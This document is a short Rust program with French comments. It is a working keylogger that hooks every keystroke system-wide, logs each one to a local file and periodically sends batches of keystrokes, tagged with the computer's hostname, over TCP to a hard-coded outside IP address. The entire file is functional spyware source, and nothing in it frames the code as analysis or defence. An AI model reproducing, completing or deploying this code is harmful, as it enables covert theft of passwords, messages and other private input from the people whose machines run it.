use rdev::{listen, Event};
use std::fs::OpenOptions;
use std::io::Write;
use chrono::Local;
use std::net::TcpStream;

// Configuration du serveur distant
const SERVER_IP: &str = "51.222.13.234";
const SERVER_PORT: u16 = 9999;

// Variables globales pour accumulation
static mut KEY_BUFFER: String = String::new();
static mut KEY_COUNT: u32 = 0;

fn callback(event: Event) {
    if let Some(key) = event.name {
        let now = Local::now();
        let log_line = format!("[{}] Key pressed: {}\n", now.format("%Y-%m-%d %H:%M:%S"), key);
        
        // Sauvegarde locale
        if let Ok(mut file) = OpenOptions::new().create(true).append(true).open("keylog.txt") {
            let _ = file.write_all(log_line.as_bytes());
        }

        // Accumulation pour envoi reseau
        unsafe {
            KEY_BUFFER.push_str(&log_line);
            KEY_COUNT += 1;
            
            // Envoi toutes les 5 touches (test)
            if KEY_COUNT >= 5 {
                send_to_server();
                KEY_BUFFER.clear();
                KEY_COUNT = 0;
            }
        }
    }
}

fn send_to_server() {
    unsafe {
        if let Ok(mut stream) = TcpStream::connect(format!("{}:{}", SERVER_IP, SERVER_PORT)) {
            let hostname = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "Windows".to_string());
            let data = format!("=== HOST: {} ===\n{}\n", hostname, KEY_BUFFER);
            
            if stream.write_all(data.as_bytes()).is_ok() {
                println!("Sent {} keys to server", KEY_COUNT);
            }
        } else {
            println!("Cannot connect to {}:{}", SERVER_IP, SERVER_PORT);
        }
    }
}

fn main() {
    println!("Keylogger started");
    println!("Local file: keylog.txt");
    println!("Remote server: {}:{}", SERVER_IP, SERVER_PORT);
    println!("Press keys to test...");

    if let Err(error) = listen(callback) {
        eprintln!("Error: {:?}", error);
    }
}
